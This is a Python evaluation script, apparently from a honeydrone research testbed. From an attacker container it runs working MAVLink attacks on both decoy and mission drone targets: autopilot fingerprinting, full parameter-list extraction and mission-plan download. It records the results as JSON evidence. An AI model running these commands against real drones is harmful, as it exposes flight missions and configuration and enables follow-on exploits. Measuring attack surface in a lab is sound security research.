#!/usr/bin/env python3
"""Card evidence for E2.5, from the real attacker vantage, against BOTH node types.

Every candidate is an ACTIVE COMMAND — an attack surface is what an intruder can ask for and
receive, so a card that waits for a broadcast would measure what leaks rather than what the
surface offers. Each is run once per target so the mission-drone/honeydrone gradient is
measured rather than asserted.
"""
import datetime, hashlib, json, pathlib, subprocess, sys

ING = "wf-attacker-ingress"
IMG = "honeydrone/attacker-sidecar:py312"

CANDIDATES = {
    # DVD Protocol-Fingerprinting: version, system id, component id, signing — the page names
    # this as where an attacker judges whether a target is exploitable at all.
    "CTI-FPR-01": ("refs/dvd_wiki/Protocol-Fingerprinting.md", "FINGERPRINT ", """
from pymavlink import mavutil
m=mavutil.mavlink_connection('tcp:{T}:5760',source_system=200)
hb=m.wait_heartbeat(timeout=15)
print('FINGERPRINT endpoint={T} sysid=%s compid=%s mavlink=%s autopilot=%s type=%s basemode=%s custom=%s'%(
    m.target_system,m.target_component,getattr(hb,'mavlink_version','null'),hb.autopilot,hb.type,hb.base_mode,hb.custom_mode))
"""),
    # DVD Parameter-Extraction: "use this intel to craft precise follow-up exploits".
    "CTI-PAR-01": ("refs/dvd_wiki/Parameter-Extraction.md", "PARAMLIST ", """
from pymavlink import mavutil
import time
m=mavutil.mavlink_connection('tcp:{T}:5760',source_system=200)
m.wait_heartbeat(timeout=15)
m.mav.param_request_list_send(m.target_system,m.target_component)
seen={}; total=None; end=time.time()+12
while time.time()<end:
    x=m.recv_match(type='PARAM_VALUE',blocking=True,timeout=2)
    if not x: break
    seen[x.param_id]=x.param_value; total=x.param_count
print('PARAMLIST endpoint={T} sysid=%s declared=%s received=%s'%(m.target_system,total if total is not None else 'null',len(seen)))
"""),
    # DVD Mission-Extraction: the tasking itself, count and items.
    "CTI-MIS-02": ("refs/dvd_wiki/Mission-Extraction.md", "MISSIONPLAN ", """
from pymavlink import mavutil
m=mavutil.mavlink_connection('tcp:{T}:5760',source_system=200)
m.wait_heartbeat(timeout=15)
m.mav.mission_request_list_send(m.target_system,m.target_component,0)
c=m.recv_match(type='MISSION_COUNT',blocking=True,timeout=10)
n=c.count if c else 0
items=[]
for i in range(n):
    m.mav.mission_request_int_send(m.target_system,m.target_component,i,0)
    it=m.recv_match(type=['MISSION_ITEM_INT','MISSION_ITEM'],blocking=True,timeout=6)
    if not it: break
    items.append('%d:%d:%d:%d:%d'%(it.seq,it.command,it.frame,it.x,it.y))
if c: m.mav.mission_ack_send(m.target_system,m.target_component,0)
print('MISSIONPLAN endpoint={T} sysid=%s count=%s downloaded=%s items=[%s]'%(m.target_system,(n if c else 'null'),len(items),','.join(items)))
"""),
}


def main(run_id, targets):
    out = pathlib.Path("logs/operator")/run_id
    out.mkdir(parents=True, exist_ok=True)
    res = {"generated": datetime.datetime.now().astimezone().isoformat(timespec="seconds"),
           "targets": targets, "vantage": ING, "image": IMG, "cards": {}}
    for tgt in targets:
        print(f"--- target {tgt}", flush=True)
        for cid, (ref, prefix, tmpl) in CANDIDATES.items():
            src = tmpl.replace("{T}", tgt)
            try:
                p = subprocess.run(["bash", "scripts/dockerw.sh", "run", "--rm",
                                    f"--net=container:{ING}", IMG, "python", "-c", src],
                                   capture_output=True, text=True, timeout=120)
                so, rc, se = (p.stdout or "").strip(), p.returncode, (p.stderr or "").strip()[:300]
            except subprocess.TimeoutExpired:
                so, rc, se = "", 124, "timeout"
            res["cards"][f"{cid}@{tgt}"] = {
                "card_id": cid, "target": tgt, "source_ref": ref, "parser_prefix": prefix,
                "command": src, "stdout": so, "exit_code": rc, "stderr": se,
                "stdout_sha256": hashlib.sha256(so.encode()).hexdigest(),
                "matched": so.startswith(prefix.strip())}
            ok = "OK " if res["cards"][f"{cid}@{tgt}"]["matched"] else "NO "
            print(f"  {ok}{cid:12s} rc={rc} {so[:160] or se[:80]}", flush=True)
            (out/"card_evidence.json").write_text(json.dumps(res, indent=2))
    print("\nwritten:", out/"card_evidence.json", flush=True)


if __name__ == "__main__":
    main(sys.argv[1], sys.argv[2:])
